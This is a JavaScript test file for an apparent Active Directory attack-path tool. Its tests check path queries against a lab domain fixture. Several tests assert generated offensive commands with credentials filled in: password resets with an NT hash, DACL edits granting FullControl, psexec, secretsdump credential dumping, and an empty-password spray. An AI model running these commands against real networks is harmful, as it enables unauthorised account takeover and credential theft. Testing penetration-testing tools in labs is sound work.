// Atlas Paths query tests - one test per query id, titled '<id>: ...'.
// check.py (check_paths_queries) fails the build if a query in
// paths/queries.js has no test here.
'use strict';
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const path = require('path');
const P = require('../../paths/parser.js');
const Gr = require('../../paths/graph.js');
const Q = require('../../paths/queries.js');

const FIX = path.join(__dirname, '..', 'fixtures');
let G, owned, bare;
test.before(async () => {
  G = Gr.build(await P.parseZip(fs.readFileSync(path.join(FIX, 'paths-ce.zip')), {now: 1}));
  owned = G.owned({creds: [{user: 'celia.almeda', scope: 'domain', kind: 'ntlm'}]}).set;
  // the same lab collected as a low-priv user from Kali: no sessions, no local groups
  const files = {};
  const JSZip = require('../../vendor/jszip.min.js');
  const z = await JSZip.loadAsync(fs.readFileSync(path.join(FIX, 'paths-ce.zip')));
  for (const n of Object.keys(z.files)) {
    const d = JSON.parse((await z.files[n].async('string')).replace(/^\uFEFF/, ''));
    if (d.meta.type === 'computers') for (const c of d.data) { c.Sessions = {Results: []}; c.LocalGroups = []; }
    files[n] = d;
  }
  bare = Gr.build(P.parseFiles(files));
});
const run = (id, ctx, g) => Q.run(id, g || G, Object.assign({owned}, ctx));
const labels = (g, xs) => xs.map(i => (g || G).label(i));
const I = q => G.find(q);

test('15 queries, unique ids, every result has the same shape', () => {
  assert.equal(Q.QUERIES.length, 15);
  assert.equal(new Set(Q.QUERIES.map(q => q.id)).size, 15);
  for (const q of Q.QUERIES) {
    const r = run(q.id, {target: I('ms02$')});
    for (const k of ['id', 'title', 'empty', 'summary', 'rows', 'paths', 'highlight']) assert.ok(k in r, `${q.id}.${k}`);
    assert.equal(typeof r.summary, 'string');
    assert.ok(r.summary.length > 10, q.id + ': one-line summary present');
    assert.ok(!r.summary.includes('\n'), q.id + ': one line');
  }
});

test('outbound-control: owned rights over users, groups, computers and domain include inherited ACLs', () => {
  const principals = ['celia.almeda', 'joe.helpdesk', 'backup_svc', 'legacy_user', 'mary.williams',
    'sql_svc', 'tom.admin'].map(I);
  const r = run('outbound-control', {owned: new Set(principals)});
  assert.equal(r.empty, false);
  const kinds = new Set(r.rows.map(x => x.path.steps.at(-1).kind));
  assert.deepEqual(kinds, new Set(['ForceChangePassword', 'GenericAll', 'GenericWrite', 'WriteDacl', 'WriteOwner', 'Owns', 'AllExtendedRights']));
  assert.ok(r.rows.some(x => x.detail === 'GenericAll on Computer' && x.label === 'sql_svc → ms01$'));
  const inherited = r.rows.find(x => x.label === 'celia.almeda → joe.helpdesk');
  assert.equal(G.describe(inherited.path), 'celia.almeda -MemberOf-> IT SUPPORT@CORP.LOCAL -ForceChangePassword-> joe.helpdesk');
  assert.ok(r.highlight.includes(I('joe.helpdesk')));
  assert.match(run('outbound-control', {owned: new Set()}).summary, /Mark a principal Owned/);
});

test('non-default-groups: operator, access and custom memberships surface while stock groups stay out', () => {
  const r = run('non-default-groups');
  assert.equal(r.empty, false);
  const groups = new Set(r.rows.map(x => x.detail));
  for (const name of ['BACKUP OPERATORS', 'SERVER OPERATORS', 'ACCOUNT OPERATORS', 'DNSADMINS',
    'REMOTE MANAGEMENT USERS', 'REMOTE DESKTOP USERS', 'IT OPS ADMINS']) {
    assert.ok([...groups].some(x => x.includes(name + '@CORP.LOCAL')), name);
  }
  assert.ok(![...groups].some(x => /DOMAIN USERS|DOMAIN COMPUTERS|^Member of USERS@/.test(x)));
  assert.ok(r.rows.some(x => x.label === 'ops.lead' && x.detail.includes('SERVER OPERATORS') && x.path.steps.length > 1), 'nested membership is visible');
  assert.ok(r.rows.some(x => x.detail.includes('DNSADMINS') && x.tags.includes('privileged group')));
  assert.ok(r.rows.some(x => x.detail.includes('REMOTE MANAGEMENT USERS') && x.tags.includes('access group')));
  assert.equal(r.rows[0].label, 'celia.almeda', 'Owned membership is first');
  assert.ok(r.rows.some(x => x.detail.includes('IT OPS ADMINS') && x.tags.includes('group controls object')),
    'a custom group with proven object rights is identified');
  assert.ok(r.highlight.includes(I('backup_svc')));
});

test('owned-to-da: the hand-worked 4-hop path, with the card for each step', () => {
  const r = run('owned-to-da');
  assert.equal(r.empty, false);
  assert.equal(G.describe(r.rows[0].path),
    'celia.almeda -MemberOf-> IT SUPPORT@CORP.LOCAL -AdminTo-> ms01$ -HasSession-> administrator -MemberOf-> DOMAIN ADMINS@CORP.LOCAL');
  assert.deepEqual(r.rows[0].path.steps.map(s => s.next && s.next.card), [null, 'v3-ad-7', 'v3-sa-postwin', null]);
  assert.match(r.summary, /^1 of 1 Owned account can reach Domain Admin .* shortest: celia\.almeda in 4 hops$/);
  // empty: the diagnostic names what the collection lacks
  const e = run('owned-to-da', {owned: new Set([I('web_svc')])}, bare);   // celia still has her ACL route; web_svc only had a box route
  assert.equal(e.empty, true);
  assert.equal(e.summary, 'No path found. Likely cause: 0 sessions in collection / no local-admin data for member servers (ms01$: not collected, ms02$: not collected) / path goes through a box not an ACL. Dump credentials from compromised boxes and re-import.');
  const none = run('owned-to-da', {owned: new Set()});
  assert.match(none.summary, /no Owned users \(add a domain cred to Loot or Mark Owned\)/);
  const nopriv = run('owned-to-da', {owned: new Set([I('mary.williams')])}, bare);
  assert.match(nopriv.summary, /Owned users have no privileges/);
});

test('owned-to-target: path to a picked node; asks for a target when none is picked', () => {
  const r = run('owned-to-target', {target: I('ms02$')});
  assert.equal(G.describe(r.rows[0].path), 'celia.almeda -MemberOf-> IT SUPPORT@CORP.LOCAL -ReadLAPSPassword-> ms02$');
  assert.ok(r.highlight.includes(I('ms02$')));
  assert.match(run('owned-to-target').summary, /^Pick a target node/);
  const e = run('owned-to-target', {target: I('tom.admin')});
  assert.equal(e.empty, true);
  assert.match(e.summary, /^No Owned account reaches tom\.admin\. No path found\. Likely cause: /);
});

test('da-ea: nested Domain Admins and Enterprise Admins', () => {
  const r = run('da-ea');
  assert.equal(r.summary, '2 Domain Admins (administrator, tom.admin), 1 Enterprise Admin (administrator)');
  const tom = r.rows.find(x => x.label === 'tom.admin');
  assert.equal(G.describe(tom.path), 'tom.admin -MemberOf-> TIER0 ADMINS@CORP.LOCAL -MemberOf-> DOMAIN ADMINS@CORP.LOCAL');
});

test('local-admin: who is admin where, Owned flagged, missing data said', () => {
  const r = run('local-admin');
  const ms01 = r.rows.find(x => x.label === 'ms01$');
  assert.match(ms01.detail, /-> 4 users; Owned: celia\.almeda/);
  assert.deepEqual(ms01.tags, ['owned admin']);
  assert.equal(r.rows.find(x => x.label === 'dc01$').detail, 'no local-admin data (only local accounts in it)');
  assert.equal(r.summary, 'Local-admin data for 2 of 3 computers; Owned accounts are admin on 1 computer - 1 without data (check them with nxc)');
  const e = run('local-admin', {}, bare);
  assert.equal(e.empty, true);
  assert.match(e.summary, /^No local-admin data: bloodhound-python as a low-priv user cannot read local groups/);
});

test('kerberoastable: krbtgt excluded, path to DA per account', () => {
  const r = run('kerberoastable');
  assert.deepEqual(r.rows.map(x => x.label), ['sql_svc', 'web_svc']);
  assert.equal(G.describe(r.rows[0].path), 'sql_svc -AllowedToDelegate-> dc01$');
  assert.match(r.summary, /^2 kerberoastable accounts \(sql_svc, web_svc\) - 2 with a path to Domain Admin\./);
  // the SPN host is the lead the graph may not draw: say where the account serves and what to do there
  assert.ok(r.rows[0].tags.includes('service on MS02'), String(r.rows[0].tags));
  assert.match(r.rows[0].detail, /runs MSSQL on MS02: crack, then log in to MSSQL there as it/);
  assert.ok(r.rows[0].tags.includes('outbound control'), 'SPN account with object control is extra flagged');
  assert.ok(r.rows[1].tags.includes('service on WEB01'));
  assert.match(r.rows[1].detail, /runs HTTP on WEB01: crack, then the web app runs as it there/);
  const e = run('kerberoastable', {}, bare);
  assert.match(e.summary, /- 1 with a path to Domain Admin/, 'web_svc loses its session route, sql_svc keeps delegation');
});

test('asrep: DONT_REQ_PREAUTH accounts; useful text when there are none', () => {
  assert.deepEqual(run('asrep').rows.map(x => x.label), ['mary.williams']);
  const g = Gr.build(P.parseFiles({'u_users.json': {meta: {type: 'users', version: 5}, data: [{ObjectIdentifier: 'S-1-5-21-4-1100', Properties: {name: 'A@L.LOCAL'}}]}}));
  const e = run('asrep', {owned: new Set()}, g);
  assert.equal(e.empty, true);
  assert.equal(e.summary, 'No AS-REP roastable accounts: no enabled user has DONT_REQ_PREAUTH set.');
});

test('pwnotreqd: PASSWD_NOTREQD accounts with the empty-password check', () => {
  const r = run('pwnotreqd');
  assert.deepEqual(r.rows.map(x => x.label), ['joe.helpdesk']);
  assert.match(r.summary, /nxc smb \$DC_IP -u users\.txt -p '' --continue-on-success/);
});

test('acl-to-da: ACL hops only, MemberOf free, 4-hop cap', () => {
  const r = run('acl-to-da');
  assert.equal(r.rows[0].path.cost, 2);
  assert.match(G.describe(r.rows[0].path), /-ForceChangePassword-> joe\.helpdesk .* -WriteDacl-> TIER0 ADMINS@CORP\.LOCAL/);
  assert.match(r.summary, /can reach Domain Admin by ACLs alone; fewest: celia\.almeda in 2 ACL hops$/);
  const e = run('acl-to-da', {owned: new Set([I('web_svc')])});
  assert.equal(e.empty, true, 'web_svc only gets there through a box (AdminTo + session)');
  assert.match(e.summary, /^No ACL-only path to Domain Admin within 4 hops\. No path found\./);
});

test('forcechange-chains: two resets to a high-value account', () => {
  const r = run('forcechange-chains');
  assert.equal(G.describe(r.rows[0].path),
    'celia.almeda -MemberOf-> IT SUPPORT@CORP.LOCAL -ForceChangePassword-> joe.helpdesk -MemberOf-> HELPDESK@CORP.LOCAL -ForceChangePassword-> backup_svc');
  assert.equal(r.rows[0].detail, '2 password resets to backup_svc');
  assert.equal(r.rows[0].path.steps[1].next.card, 'v3-adx-11');
  const e = run('forcechange-chains', {owned: new Set([I('web_svc')])});
  assert.equal(e.empty, true);
  assert.equal(e.summary, 'No Owned account can reset a high-value password yet, but 1 principal can (HELPDESK@CORP.LOCAL) - own one of them.');
});

test('dcsync: non-default holders first, default-only domains said plainly', () => {
  const r = run('dcsync');
  assert.deepEqual(r.rows.filter(x => x.tags.includes('non-default')).map(x => x.label).sort(),
    ['IT OPS ADMINS@CORP.LOCAL', 'backup_svc', 'svc_adsync'], 'GenericAll and AllExtendedRights on the domain count');
  assert.ok(!r.rows.some(x => x.label === 'HELPDESK@CORP.LOCAL'), 'GetChanges alone is not DCSync');
  assert.equal(r.summary, '3 non-default DCSync holders: svc_adsync, backup_svc, IT OPS ADMINS@CORP.LOCAL - own one and DCSync the domain.');
  assert.match(r.rows.find(x => x.label === 'DOMAIN CONTROLLERS@CORP.LOCAL').detail, /1 member: dc01\$/);
  assert.equal(r.rows[0].path.steps[0].next.card, 'v3-ad-14');
  // a domain with only the defaults: the answer is informative, not "empty"
  const g = Gr.build(P.parseFiles({
    'g_groups.json': {meta: {type: 'groups', version: 5}, data: [{ObjectIdentifier: 'S-1-5-21-3-512', Properties: {name: 'DOMAIN ADMINS@L.LOCAL'}}]},
    'd_domains.json': {meta: {type: 'domains', version: 5}, data: [{ObjectIdentifier: 'S-1-5-21-3', Properties: {name: 'L.LOCAL'},
      Aces: [{PrincipalSID: 'S-1-5-21-3-512', PrincipalType: 'Group', RightName: 'GetChanges'}, {PrincipalSID: 'S-1-5-21-3-512', PrincipalType: 'Group', RightName: 'GetChangesAll'}]}]}}));
  const d = run('dcsync', {owned: new Set()}, g);
  assert.equal(d.empty, false);
  assert.equal(d.summary, 'Domain only has the default DCSync holders (DOMAIN ADMINS@L.LOCAL) - no non-default holders found.');
});

test('laps-gmsa: read rights, Owned holder flagged', () => {
  const r = run('laps-gmsa');
  assert.equal(r.rows.length, 2);
  assert.match(r.rows.find(x => x.detail.startsWith('LAPS')).detail, /LAPS on ms02\$ \(1 user\) - Owned: celia\.almeda/);
  assert.equal(r.summary, '2 LAPS / gMSA read rights; 1 held by an Owned account - read it now.');
  const gm = r.rows.find(x => x.detail.startsWith('gMSA')).path.steps[0].next;
  assert.match(gm.hint, /nxc ldap \$DC_IP .* --gmsa/);
});

test('unconstrained: non-DC computers only', () => {
  const r = run('unconstrained');
  assert.deepEqual(r.rows.map(x => x.label), ['ms02$']);
  assert.match(r.summary, /DCs excluded: 1\)\.$/);
});

test('high-value: protected groups, nested members, Owned flagged', () => {
  const r = run('high-value', {owned: new Set([I('backup_svc')])});
  assert.match(r.summary, /^9 protected groups, 5 high-value accounts .* - Owned: backup_svc$/);
  assert.match(r.rows.find(x => x.label === 'ACCOUNT OPERATORS@CORP.LOCAL').detail, /1 member: ops\.lead/);
  assert.ok(r.paths.length > 0, 'the graph shows membership, not isolated nodes');
  assert.ok(r.paths.every(p => p.steps.every(s => s.kind === 'MemberOf')));
  assert.ok(r.paths.some(p => G.describe(p) ===
    'tom.admin -MemberOf-> TIER0 ADMINS@CORP.LOCAL -MemberOf-> DOMAIN ADMINS@CORP.LOCAL'));
});

test('collection gaps per host: failed, empty, unreachable, absent', () => {
  const D = 'S-1-5-21-2-';
  const g = Gr.build(P.parseFiles({'c_computers.json': {meta: {type: 'computers', version: 5}, data: [
    {ObjectIdentifier: D + '1101', Properties: {name: 'A.L.LOCAL'}, LocalAdmins: {Collected: false, FailureReason: 'StatusAccessDenied', Results: []}, Sessions: {Collected: true, Results: []}},
    {ObjectIdentifier: D + '1102', Properties: {name: 'B.L.LOCAL'}, LocalAdmins: {Collected: true, Results: []}},
    {ObjectIdentifier: D + '1103', Properties: {name: 'C.L.LOCAL'}, Status: {Connectable: false, Error: 'PortNotOpen'}},
    {ObjectIdentifier: D + '1104', Properties: {name: 'D.L.LOCAL'}}]}}));
  const why = n => Q.collectWhy(g, g.find(n), 'admins');
  assert.deepEqual(['a$', 'b$', 'c$', 'd$'].map(why), ['StatusAccessDenied', 'collected but empty', 'PortNotOpen', 'not collected']);
  assert.equal(Q.collectWhy(g, g.find('a$'), 'sessions'), 'collected but empty');
  // bloodhound-python: Sessions ran, Privileged/RegistrySessions Collected:false - that is empty, not failed
  const bp = Gr.build(P.parseFiles({'c_computers.json': {meta: {type: 'computers', version: 5}, data: [{ObjectIdentifier: D + '1201', Properties: {name: 'E.L.LOCAL'},
    Sessions: {Collected: true, FailureReason: null, Results: []}, PrivilegedSessions: {Collected: false, FailureReason: null, Results: []},
    RegistrySessions: {Collected: false, FailureReason: null, Results: []}}]}}));
  assert.equal(Q.collectWhy(bp, bp.find('e$'), 'sessions'), 'collected but empty');
  const r = Q.run('local-admin', g, {owned: new Set()});
  assert.match(r.summary, /^No local-admin data/);
  assert.equal(r.rows.find(x => x.label === 'a$').detail, 'no local-admin data (StatusAccessDenied)');
  assert.match(Q.run('owned-to-da', g, {owned: new Set()}).summary, /no local-admin data for member servers \(a\$: StatusAccessDenied, b\$: collected but empty, c\$: PortNotOpen, d\$: not collected\)/);
});

test('step commands: filled with real names, the actor\'s Loot secret, and reset passwords carried forward', () => {
  const celia = I('celia.almeda');
  const acl = G.shortest([celia], G.daGroups(), {kinds: Gr.ACL_KINDS, free: ['MemberOf']});
  const c = Q.stepCommands(G, acl, {dcIp: '10.0.0.1', secretFor: i => (i === celia ? {kind: 'nt', value: '31d6cfe0d16ae931b73c59d7e0c089c0'} : null)}).filter(Boolean);
  assert.deepEqual(c, [
    "net rpc password 'joe.helpdesk' 'NewPassword123!' --pw-nt-hash -U 'corp.local/celia.almeda%31d6cfe0d16ae931b73c59d7e0c089c0' -S 10.0.0.1",
    "impacket-dacledit -action write -rights FullControl -principal 'joe.helpdesk' -target 'TIER0 ADMINS' 'corp.local'/'joe.helpdesk':'NewPassword123!' -dc-ip 10.0.0.1 && net rpc group addmem 'TIER0 ADMINS' 'joe.helpdesk' -U 'corp.local/joe.helpdesk%NewPassword123!' -S 10.0.0.1"]);
  const da = G.shortest([celia], G.daGroups());
  const d = Q.stepCommands(G, da, {dcIp: '10.0.0.1', ipFor: i => (i === I('ms01$') ? '10.0.0.5' : null), secretFor: i => (i === celia ? {kind: 'password', value: "it's"} : null)});
  assert.deepEqual(d, [null, "impacket-psexec 'corp.local'/'celia.almeda':'it'\\''s'@10.0.0.5", null, null], 'quotes escaped, IP from the box');
  // nothing known: visible placeholders, never an unquoted <...> (a shell redirect)
  const z = Q.stepCommands(G, G.shortest([I('legacy_user')], [I('CORP.LOCAL')]), {}).filter(Boolean);
  assert.deepEqual(z, ["impacket-secretsdump 'corp.local'/'legacy_user':'<PASS>'@$DC_IP -just-dc-user administrator"]);
});

test('step commands: every one generated on the fixture parses in bash and zsh', () => {
  const {execFileSync} = require('child_process');
  const cmds = new Set();
  const env = {dcIp: '10.0.0.1', secretFor: i => (i % 2 ? {kind: 'nt', value: 'aad3b435b51404eeaad3b435b51404ee'} : {kind: 'password', value: "P@ss'w0rd!"})};
  for (const q of Q.QUERIES) {
    for (const r of Q.run(q.id, G, {owned: G.owned({creds: [{user: 'celia.almeda', scope: 'domain'}, {user: 'web_svc', scope: 'domain'}, {user: 'legacy_user', scope: 'domain'}]}).set, target: I('ms02$')}).rows)
      for (const c of Q.stepCommands(G, r.path, env)) if (c) cmds.add(c);
  }
  assert.ok(cmds.size >= 6, String(cmds.size));
  for (const c of cmds) for (const sh of ['bash', 'zsh']) execFileSync(sh, ['-n', '-c', c]);   // throws on a syntax error
});

test('hide default routes: path queries go around Domain Users and the built-in admin groups', () => {
  const D = 'S-1-5-21-6-', u = (rid, name, aces) => ({ObjectIdentifier: D + rid, PrimaryGroupSID: D + '513', Properties: {name: name + '@L.LOCAL', enabled: true}, Aces: aces || []});
  const ace = (rid, right) => ({PrincipalSID: D + rid, PrincipalType: rid === 513 ? 'Group' : 'User', RightName: right});
  const g = Gr.build(P.parseFiles({
    'u_users.json': {meta: {type: 'users', version: 5}, data: [
      u(1100, 'ME'), u(1101, 'X', [ace(513, 'GenericAll')]),          // every domain user owns X: the default route
      u(1102, 'Y', [ace(1100, 'ForceChangePassword')]), u(1103, 'W', [ace(1102, 'GenericAll')]), u(1104, 'Z', [ace(1103, 'GenericWrite')])]},
    'g_groups.json': {meta: {type: 'groups', version: 5}, data: [
      {ObjectIdentifier: D + '513', Properties: {name: 'DOMAIN USERS@L.LOCAL'}},
      {ObjectIdentifier: D + '512', Properties: {name: 'DOMAIN ADMINS@L.LOCAL'}, Members: [{ObjectIdentifier: D + '1101', ObjectType: 'User'}, {ObjectIdentifier: D + '1104', ObjectType: 'User'}]}]}}));
  const me = new Set([g.find('me')]);
  assert.ok(g.defaultGroups().has(g.find('DOMAIN USERS@L.LOCAL')));
  const all = Q.run('owned-to-da', g, {owned: me});
  assert.equal(g.describe(all.rows[0].path), 'me -MemberOf-> DOMAIN USERS@L.LOCAL -GenericAll-> x -MemberOf-> DOMAIN ADMINS@L.LOCAL');
  const hid = Q.run('owned-to-da', g, {owned: me, hideDefault: true});
  assert.equal(g.describe(hid.rows[0].path), 'me -ForceChangePassword-> y -GenericAll-> w -GenericWrite-> z -MemberOf-> DOMAIN ADMINS@L.LOCAL');
  assert.match(hid.summary, / \(default-group routes hidden\)$/);
  assert.equal(Q.run('acl-to-da', g, {owned: me, hideDefault: true}).rows[0].path.cost, 3);
  assert.equal(hid.hideable, true);
  assert.equal(Q.run('dcsync', G, {owned, hideDefault: true}).hideable, false, 'non-path queries ignore the switch');
});

test('group holders: a group never runs a command - one line per member, Loot secret or <PASS>, Active cred first', () => {
  const r = run('dcsync');
  const da = r.rows.find(x => x.label === 'DOMAIN ADMINS@CORP.LOCAL').path;
  assert.deepEqual(Q.stepCommands(G, da, {dcIp: '10.0.0.1'}), [null], 'no "corp.local/DOMAIN ADMINS" line any more');
  const tom = I('tom.admin'), adm = I('administrator');
  let sets = Q.stepCommandSets(G, da, {dcIp: '10.0.0.1', secretFor: i => (i === tom ? {kind: 'password', value: 'T0m!'} : null)});
  assert.deepEqual(sets[0].map(l => [l.label, l.inLoot, l.active, l.command]), [
    ['tom.admin', true, false, "impacket-secretsdump 'corp.local'/'tom.admin':'T0m!'@10.0.0.1 -just-dc-user administrator"],
    ['administrator', false, false, "impacket-secretsdump 'corp.local'/'administrator':'<PASS>'@10.0.0.1 -just-dc-user administrator"]]);
  sets = Q.stepCommandSets(G, da, {dcIp: '10.0.0.1', activeNode: adm, secretFor: i => (i === adm ? {kind: 'nt', value: 'aad3b435b51404eeaad3b435b51404ee'} : null)});
  assert.equal(sets[0][0].label, 'administrator');
  assert.equal(sets[0][0].active, true);
  assert.equal(sets[0][0].command, "impacket-secretsdump -hashes :aad3b435b51404eeaad3b435b51404ee 'corp.local'/'administrator'@10.0.0.1 -just-dc-user administrator");
  const dcs = Q.stepCommandSets(G, r.rows.find(x => x.label === 'DOMAIN CONTROLLERS@CORP.LOCAL').path, {dcIp: '10.0.0.1'});
  assert.equal(dcs[0][0].label, 'dc01$');
  assert.equal(dcs[0][0].warn, 'Needs dc01$ machine-account hash - not substitutable from Loot unless you already own DC01 (chicken-and-egg)');
  // a user holder is still one line, unlabelled by group
  assert.equal(Q.stepCommandSets(G, r.rows.find(x => x.label === 'svc_adsync').path, {dcIp: '10.0.0.1'})[0].length, 1);
});

test('every NEXT step names a card or a hint', () => {
  for (const [k, v] of Object.entries(Q.NEXT)) assert.ok(v.card || v.hint, k);
});

test('every query under 1s on ~10k edges', () => {
  const D = 'S-1-5-21-8-', users = [], groups = [], computers = [];
  for (let i = 0; i < 500; i++) users.push({ObjectIdentifier: D + (2000 + i), PrimaryGroupSID: D + '513', Properties: {name: `U${i}@BIG.LOCAL`, enabled: true, hasspn: i % 40 === 0},
    Aces: Array.from({length: 12}, (_, j) => ({PrincipalSID: D + (2000 + (i * 7 + j * 31) % 500), PrincipalType: 'User', RightName: ['GenericAll', 'ForceChangePassword', 'WriteDacl', 'Owns'][j % 4]}))});
  for (let i = 0; i < 60; i++) groups.push({ObjectIdentifier: D + (1000 + i), Properties: {name: `G${i}@BIG.LOCAL`},
    Members: Array.from({length: 40}, (_, j) => ({ObjectIdentifier: D + (2000 + (i * 13 + j) % 500), ObjectType: 'User'}))});
  groups.push({ObjectIdentifier: D + '512', Properties: {name: 'DOMAIN ADMINS@BIG.LOCAL'}, Members: [{ObjectIdentifier: D + '2499', ObjectType: 'User'}]});
  for (let i = 0; i < 50; i++) computers.push({ObjectIdentifier: D + (5000 + i), Properties: {name: `C${i}.BIG.LOCAL`},
    LocalGroups: [{ObjectIdentifier: `${D}${5000 + i}-544`, Results: Array.from({length: 10}, (_, j) => ({ObjectIdentifier: D + (1000 + (i + j) % 60), ObjectType: 'Group'}))}],
    Sessions: {Results: Array.from({length: 8}, (_, j) => ({UserSID: D + (2000 + (i * 3 + j) % 500)}))}});
  const g = Gr.build(P.parseFiles({'u_users.json': {meta: {type: 'users', version: 6}, data: users},
    'g_groups.json': {meta: {type: 'groups', version: 6}, data: groups}, 'c_computers.json': {meta: {type: 'computers', version: 6}, data: computers}}));
  const ctx = {owned: new Set(Array.from({length: 20}, (_, i) => g.find('u' + i))), target: g.find('u499')};
  for (const q of Q.QUERIES) {
    const t0 = process.hrtime.bigint();
    Q.run(q.id, g, ctx);
    const ms = Number(process.hrtime.bigint() - t0) / 1e6;
    assert.ok(ms < 1000, `${q.id}: ${ms.toFixed(0)} ms`);
  }
});
